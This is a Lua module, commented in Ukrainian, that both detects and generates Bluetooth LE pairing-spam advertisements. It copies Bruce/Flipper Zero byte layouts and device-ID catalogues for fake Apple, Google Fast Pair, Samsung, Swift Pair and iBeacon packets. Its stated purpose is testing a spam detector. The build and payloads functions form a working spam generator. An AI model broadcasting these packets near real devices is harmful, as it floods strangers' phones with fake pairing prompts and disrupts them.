-- Відбитки BLE-спаму сполучення — байт-у-байт за Bruce FW (src/modules/ble/ble_spam.cpp), яке само портоване з
-- Flipper Zero. match(parsed) каже, від кого реклама (ключ категорії) або nil. build(cat, idx) будує один AD-пакет
-- для генератора. Генератор крутить MAC сам (ядро); тут лише вміст реклами. Реклама несполучна — на телефони
-- спливайок не дає, це перевірка детектора між пристроями nilka.
local M = {}

local schar = string.char
local function B(t)
  local o = {}
  for i = 1, #t do o[i] = schar(t[i] & 0xFF) end
  return table.concat(o)
end
local function rnd(n)
  local t = {}
  for i = 1, n do t[i] = math.random(0, 255) end
  return B(t)
end

-- ============================================================ каталоги (за Bruce)

-- Apple ProximityPair: {назва, device_id} — спливайка «<пристрій> поруч» / «не ваш пристрій»
M.APPLE_DEV = {
  {"AirPods Pro", 0x0E20}, {"AirPods Pro 2nd Gen", 0x1420}, {"AirPods Pro 2 USB-C", 0x2420},
  {"AirPods 4 ANC", 0x2820}, {"AirPods 4", 0x2920}, {"AirPods Max USB-C", 0x2B20},
  {"Beats Powerbeats Pro 2", 0x2C20}, {"Beats Solo 3", 0x0620}, {"AirPods Max", 0x0A20},
  {"Beats Flex", 0x1020}, {"AirTag", 0x0055}, {"Hermes AirTag", 0x0030}, {"AirPods", 0x0220},
  {"AirPods 2nd Gen", 0x0F20}, {"AirPods 3rd Gen", 0x1320}, {"Powerbeats 3", 0x0320},
  {"Powerbeats Pro", 0x0B20}, {"Beats Solo Pro", 0x0C20}, {"Beats Studio Buds", 0x1120},
  {"Beats X", 0x0520}, {"Beats Studio 3", 0x0920}, {"Beats Studio Pro", 0x1720},
  {"Beats Fit Pro", 0x1220}, {"Beats Studio Buds+", 0x1620}, {"Beats Solo 4", 0x2520},
  {"Beats Solo Buds", 0x2620}, {"Powerbeats Fit", 0x2F20},
}

-- Apple Continuity NearbyAction — коди дій (модалки «Setup New Phone», «AppleTV» тощо)
M.NA_ACTIONS = {0x13, 0x24, 0x05, 0x27, 0x20, 0x19, 0x1E, 0x09, 0x2F, 0x02, 0x0B, 0x01, 0x06, 0x0D, 0x2B}

-- Google Fast Pair — 3-байтні коди моделей (спливайка «New device nearby» на Android)
M.FASTPAIR = {
  0x0001F0, 0x000047, 0x470000, 0x00000A, 0x0A0000, 0x00000B, 0x0B0000, 0x00000D, 0x000007, 0x070000,
  0x000009, 0x090000, 0x000048, 0x001000, 0x00B727, 0x01E5CE, 0x0200F0, 0x00F7D4, 0xF00002, 0xF00400,
  0x1E89A7, 0x0577B1, 0x05A9BC, 0xCD8256, 0x0000F0, 0xF00000, 0x821F66, 0xF52494, 0x718FA4, 0x0002F0,
  0x92BBBD, 0x000006, 0x060000, 0xD446A7, 0x2D7A23, 0x038B91, 0x02F637, 0x02D886, 0xF00001, 0xF00201,
  0xF00209, 0xF00205, 0xF00305, 0xF00E97, 0x04ACFC, 0x04AA91, 0x04AFB8, 0x05A963, 0x05AA91, 0x05C452,
  0x05C95C, 0x0602F0, 0x0603F0, 0x1E8B18, 0x1E955B, 0x06AE20, 0x06C197, 0x06C95C, 0x06D8FC, 0x0744B6,
  0x07A41C, 0x07C95C, 0x07F426, 0x0102F0, 0x054B2D, 0x0660D7, 0x0103F0, 0x0903F0, 0x9ADB11, 0x8B66AB,
  0xD99CA1, 0x77FF67, 0xAA187F, 0xDCE9EA, 0x87B25F, 0x1448C9, 0x13B39D, 0x7C6CDB, 0x005EF9, 0xE2106F,
  0xB37A62, 0x92ADC9,
}

-- Samsung EasySetup — Galaxy Watch (1-байтна модель)
M.WATCH = {
  0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13,
  0x14, 0x15, 0x16, 0x17, 0x18, 0x1B, 0x1C, 0x1D, 0x1E, 0x20, 0x21, 0x22, 0x23, 0x24, 0x25, 0x26,
  0x27, 0x28, 0x29, 0x2A, 0x30, 0x31, 0x32, 0x33, 0x34, 0x35, 0x40, 0x41, 0x42, 0x60, 0x61, 0x62,
}
-- Samsung EasySetup — Galaxy Buds (3-байтний код кольору)
M.BUDS = {
  0xEE7A0C, 0x9D1700, 0x39EA48, 0xA7C62C, 0x850116, 0x3D8F41, 0x3B6D02, 0xAE063C, 0xB8B905, 0xEAAA17,
  0xD30704, 0x9DB006, 0x101F1A, 0x859608, 0x8E4503, 0x2C6740, 0x3F6718, 0x42C519, 0xAE073A, 0x011716,
  0x123456, 0x654321, 0x789ABC, 0xDEF123, 0x456789, 0xABC123, 0x321654, 0x987654, 0x654987, 0x321987,
}

-- Microsoft Swift Pair — імена-пресети (вони ж у рекламі)
M.SWIFT = {"Generic Swift Pair", "Never Gonna Give You Up", "Bill Nye's iPhone", "Skibidi Toilet", "67",
           "FBI Surveillance Van"}
-- BLE Beacon — імена-пресети (iBeacon)
M.BEACON = {"NeverGonnaGiveYoUp", "Bill Nye's iPhone", "Skibidi Toilet", "67", "FBISurveillanceVan"}

-- Порядок і назви категорій (як у Bruce)
M.CAT_ORDER = {"apple_pair", "apple_action", "apple_notmine", "android", "swiftpair", "samsung", "beacon"}
M.BRAND = {
  apple_pair = "Apple pairing prompt",
  apple_action = "Apple action modal",
  apple_notmine = "Apple not your device",
  android = "Android device alert",
  swiftpair = "Windows swift pair",
  samsung = "Samsung BLE spam",
  beacon = "BLE Beacon spam",
}

-- ============================================================ розпізнати (детектор)

-- parsed (ble.adv.parse) -> ключ категорії або nil
function M.match(p)
  local c, m = p.company, p.mfg or ""
  if c == 0x004C then
    local t = m:byte(1)
    if t == 0x0F then return "apple_action" end                               -- NearbyAction
    if t == 0x07 then return (m:byte(3) == 0x01) and "apple_notmine" or "apple_pair" end -- ProximityPair (prefix)
    if t == 0x02 and m:byte(2) == 0x15 then return "beacon" end               -- iBeacon
  end
  if c == 0x0075 then return "samsung" end                                     -- Watch (0x01) або Buds (0x42)
  if p.sdata[0xFE2C] then return "android" end                                 -- Fast Pair
  if c == 0x0006 and m:byte(1) == 0x03 and m:byte(2) == 0x00 and m:byte(3) == 0x80 then return "swiftpair" end
  return nil
end

-- ============================================================ згенерувати (байт-точно за Bruce)

-- ProximityPair, 31 байт: 1E FF 4C 00 07 19 prefix idHi idLo 55 [bat:3] 00 00 [enc:16]
local function proximity(prefix, id)
  return B{0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, prefix, (id >> 8) & 0xFF, id & 0xFF, 0x55} ..
         rnd(3) .. B{0x00, 0x00} .. rnd(16)
end

-- NearbyAction: [Flags 02 01 06] 0A FF 4C 00 0F 05 flags action [rnd:3]
local function nearby(action)
  local flags = 0xC0
  if action == 0x20 and math.random(2) == 1 then flags = flags - 1 end
  if action == 0x09 and math.random(2) == 1 then flags = 0x40 end
  return B{0x02, 0x01, 0x06, 0x0A, 0xFF, 0x4C, 0x00, 0x0F, 0x05, flags, action} .. rnd(3)
end

-- Fast Pair, 14 байт: 03 03 2C FE 06 16 2C FE m16 m8 m0 02 0A tx
local function fastpair(model)
  local tx = (math.random(0, 119) - 100) & 0xFF
  return B{0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C, 0xFE,
           (model >> 16) & 0xFF, (model >> 8) & 0xFF, model & 0xFF, 0x02, 0x0A, tx}
end

-- Swift Pair: [Flags 02 01 06] (6+n) FF 06 00 03 00 80 <name>
local function swift(name)
  if #name > 21 then name = name:sub(1, 21) end
  return B{0x02, 0x01, 0x06, 6 + #name, 0xFF, 0x06, 0x00, 0x03, 0x00, 0x80} .. name
end

-- Samsung Watch, 18 байт: [Flags] 0E FF 75 00 01 00 02 00 01 01 FF 00 00 43 model
local function samsungWatch(model)
  return B{0x02, 0x01, 0x06, 0x0E, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, model}
end

-- Samsung Buds, 31 байт (другий «обрізаний» запис 10 FF 75 — як у Flipper)
local function samsungBuds(model)
  return B{0x1B, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21, 0x01, 0x09,
           (model >> 16) & 0xFF, (model >> 8) & 0xFF, 0x01, model & 0xFF,
           0x06, 0x3C, 0x94, 0x8E, 0x00, 0x00, 0x00, 0x00, 0xC7, 0x00, 0x10, 0xFF, 0x75}
end

-- iBeacon, 27 байт: 1A FF 4C 00 02 15 [uuid:16] [major/minor:4] C5. UUID із назви — щоб пресет був розпізнаваний
local function beacon(name)
  local uuid = (name .. ("\0"):rep(16)):sub(1, 16)
  return B{0x1A, 0xFF, 0x4C, 0x00, 0x02, 0x15} .. uuid .. rnd(4) .. schar(0xC5)
end

-- Список пристроїв категорії для пікера: {name, ...}
function M.devices(cat)
  local out = {}
  if cat == "apple_pair" or cat == "apple_notmine" then
    for _, d in ipairs(M.APPLE_DEV) do out[#out + 1] = d[1] end
  elseif cat == "apple_action" then
    for _, a in ipairs(M.NA_ACTIONS) do out[#out + 1] = string.format("Action 0x%02X", a) end
  elseif cat == "android" then
    for _, m in ipairs(M.FASTPAIR) do out[#out + 1] = string.format("Fast Pair 0x%06X", m) end
  elseif cat == "swiftpair" then
    for _, n in ipairs(M.SWIFT) do out[#out + 1] = n end
  elseif cat == "samsung" then
    for _, m in ipairs(M.WATCH) do out[#out + 1] = string.format("Galaxy Watch 0x%02X", m) end
    for _, m in ipairs(M.BUDS) do out[#out + 1] = string.format("Galaxy Buds 0x%06X", m) end
  elseif cat == "beacon" then
    for _, n in ipairs(M.BEACON) do out[#out + 1] = n end
  end
  return out
end

function M.count(cat)
  if cat == "apple_pair" or cat == "apple_notmine" then return #M.APPLE_DEV end
  if cat == "apple_action" then return #M.NA_ACTIONS end
  if cat == "android" then return #M.FASTPAIR end
  if cat == "swiftpair" then return #M.SWIFT end
  if cat == "samsung" then return #M.WATCH + #M.BUDS end
  if cat == "beacon" then return #M.BEACON end
  return 0
end

-- Один AD-пакет для категорії й індексу пристрою (1-based у списку M.devices)
function M.build(cat, idx)
  if cat == "apple_pair" then return proximity(0x07, M.APPLE_DEV[idx][2]) end
  if cat == "apple_notmine" then return proximity(0x01, M.APPLE_DEV[idx][2]) end
  if cat == "apple_action" then return nearby(M.NA_ACTIONS[idx]) end
  if cat == "android" then return fastpair(M.FASTPAIR[idx]) end
  if cat == "swiftpair" then return swift(M.SWIFT[idx]) end
  if cat == "samsung" then
    if idx <= #M.WATCH then return samsungWatch(M.WATCH[idx]) end
    return samsungBuds(M.BUDS[idx - #M.WATCH])
  end
  if cat == "beacon" then return beacon(M.BEACON[idx]) end
end

-- Побудувати список реклам за вибором. sel: nil (усе) або {[cat]=true (уся категорія) | {[idx]=true,...}}
function M.payloads(sel)
  local out = {}
  for _, cat in ipairs(M.CAT_ORDER) do
    local s = sel and sel[cat]
    if sel == nil or s then
      local n = M.count(cat)
      if s == true or sel == nil then
        for i = 1, n do out[#out + 1] = M.build(cat, i) end
      elseif type(s) == "table" then
        for i = 1, n do if s[i] then out[#out + 1] = M.build(cat, i) end end
      end
    end
  end
  -- перемішати, щоб у будь-якому вікні були всі вибрані бренди (ядро крутить список послідовно), як випадковий вибір Bruce
  for i = #out, 2, -1 do
    local j = math.random(i)
    out[i], out[j] = out[j], out[i]
  end
  return out
end

return M
